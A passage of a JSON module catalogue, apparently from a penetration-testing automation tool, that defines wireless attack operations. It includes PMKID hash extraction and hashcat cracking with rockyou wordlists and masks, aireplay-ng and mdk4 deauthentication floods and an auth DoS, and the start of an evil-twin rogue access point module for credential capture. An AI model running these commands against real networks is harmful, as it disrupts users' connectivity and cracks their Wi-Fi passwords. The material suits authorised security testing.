            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hcxpcapngtool",
          "args": [
            "-o",
            "{artifacts}/pmkid.16800",
            "--pmkid",
            "{artifacts}/pmkid/target.pcapng"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Straight Dict Crack 22000",
          "label": "Straight Dict Crack 22000",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_straight_dict_crack_22000_hashcat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "-a",
            "0",
            "{artifacts}/pmkid.22000",
            "{wl:passwords/rockyou.txt}",
            "--potfile-disable"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rule Based Crack 22000",
          "label": "Rule Based Crack 22000",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_rule_based_crack_22000_hashcat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "-a",
            "0",
            "{artifacts}/pmkid.22000",
            "{wl:passwords/rockyou.txt}",
            "-r",
            "{wl:rules/best66.rule}",
            "--potfile-disable"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mask Attack 22000",
          "label": "Mask Attack 22000",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_mask_attack_22000_hashcat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "-a",
            "3",
            "{artifacts}/pmkid.22000",
            "?u?l?l?l?l?d?d?d?d",
            "--potfile-disable"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cracked Potfile Review",
          "label": "Cracked Potfile Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_cracked_potfile_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "~/.hashcat/hashcat.potfile"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Target Bssid Match Hunt",
          "label": "Target Bssid Match Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_target_bssid_match_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-E",
            "{bssid}",
            "{artifacts}/pmkid.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmkid Entry Count",
          "label": "Pmkid Entry Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_entry_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/pmkid.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmkid Artifact Verify",
          "label": "Pmkid Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/pmkid.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmkid Hash Snapshot",
          "label": "Pmkid Hash Snapshot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_hash_snapshot_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/pmkid.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmkid Dedup Sort",
          "label": "Pmkid Dedup Sort",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_dedup_sort_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/pmkid.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmkid Parse To Json",
          "label": "Pmkid Parse To Json",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_parse_to_json_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "pmkid_parse.py",
            "--in",
            "{artifacts}/pmkid.22000",
            "--out",
            "{artifacts}/pmkid.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Show Cracked Only",
          "label": "Show Cracked Only",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_show_cracked_only_hashcat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "{artifacts}/pmkid.22000",
            "--show",
            "--potfile-disable",
            "-o",
            "{artifacts}/pmkid_cracked.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmkid Report Build",
          "label": "Pmkid Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "pmkid_report.py",
            "--in",
            "{artifacts}/pmkid.json",
            "--out",
            "{artifacts}/pmkid_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Info Table Dump",
          "label": "Ap Info Table Dump",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_ap_info_table_dump_hcxpcapngtool.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hcxpcapngtool",
          "args": [
            "-X",
            "{artifacts}/pmkid/ap_info.txt",
            "{artifacts}/pmkid/sweep.pcapng"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.deauth-testing",
      "phase": "wireless",
      "label": "DEAUTH TESTING",
      "summary": "Controlled deauthentication and resilience testing",
      "risk": "R3",
      "noise": "high",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        },
        {
          "key": "bssid",
          "type": "target",
          "required": true
        },
        {
          "key": "channel",
          "type": "port",
          "required": true
        },
        {
          "key": "client",
          "type": "text",
          "required": false
        },
        {
          "key": "client_ip",
          "type": "ip/cidr",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Single Deauth Test",
          "label": "Single Deauth Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_single_deauth_test_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--deauth",
            "1",
            "-a",
            "{bssid}",
            "-c",
            "{client}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Burst Deauth Test",
          "label": "Burst Deauth Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_burst_deauth_test_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--deauth",
            "10",
            "-a",
            "{bssid}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mdk Deauth Flood",
          "label": "Mdk Deauth Flood",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_mdk_deauth_flood_mdk4.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "mdk4",
          "args": [
            "{iface}",
            "d",
            "-B",
            "{bssid}",
            "-c",
            "{channel}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mdk Auth DoS Probe",
          "label": "Mdk Auth DoS Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_mdk_auth_dos_probe_mdk4.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "mdk4",
          "args": [
            "{iface}",
            "a",
            "-a",
            "{bssid}",
            "-m"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Drop Watch",
          "label": "Client Drop Watch",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_client_drop_watch_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "-c",
            "{channel}",
            "--bssid",
            "{bssid}",
            "-w",
            "{artifacts}/deauth/watch"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Deauth Frame Count",
          "label": "Deauth Frame Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_deauth_frame_count_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/deauth/watch-01.cap",
            "-Y",
            "wlan.fc.type_subtype==12",
            "-T",
            "fields",
            "-e",
            "wlan.sa"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Disassoc Frame Count",
          "label": "Disassoc Frame Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_disassoc_frame_count_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/deauth/watch-01.cap",
            "-Y",
            "wlan.fc.type_subtype==10",
            "-T",
            "fields",
            "-e",
            "wlan.da"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Scapy Custom Deauth",
          "label": "Scapy Custom Deauth",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_scapy_custom_deauth_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "scapy_deauth.py",
            "--iface",
            "{iface}",
            "--bssid",
            "{bssid}",
            "--count",
            "3"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "80211w Mgmt Frame Probe",
          "label": "80211w Mgmt Frame Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_80211w_mgmt_frame_probe_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "pmf_probe.py",
            "--bssid",
            "{bssid}",
            "--iface",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Deauth Source Extract",
          "label": "Deauth Source Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_deauth_source_extract_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-oE",
            "[0-9a-f:]{{17}}",
            "{artifacts}/deauth/watch-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Deauth Count Tally",
          "label": "Deauth Count Tally",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_deauth_count_tally_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/deauth/frames.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Deauth Cap Verify",
          "label": "Deauth Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_deauth_cap_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/deauth/watch-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Deauth Cap Hash",
          "label": "Deauth Cap Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_deauth_cap_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/deauth/watch-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Station Recovery Check",
          "label": "Station Recovery Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_station_recovery_check_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "wlan0",
            "station",
            "dump"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Recovery Latency",
          "label": "Client Recovery Latency",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_client_recovery_latency_ping.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "ping",
          "args": [
            "-c",
            "10",
            "{client_ip}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Deauth Report Build",
          "label": "Deauth Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_deauth_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "deauth_report.py",
            "--in",
            "{artifacts}/deauth/",
            "--out",
            "{artifacts}/deauth_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Affected Client Dedup",
          "label": "Affected Client Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_deauth_testing_affected_client_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "client_ip",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client_ip"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/deauth/clients.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.evil-twin",
      "phase": "wireless",
      "label": "EVIL TWIN",
      "summary": "Rogue AP deployment for credential and traffic capture testing",
      "risk": "R3",
      "noise": "high",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0"
        },
        {
          "key": "ssid",
          "type": "text",
          "required": true
        },
        {
          "key": "rogue_bssid",
          "type": "mac",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Hostapd Conf Build",
          "label": "Hostapd Conf Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_hostapd_conf_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
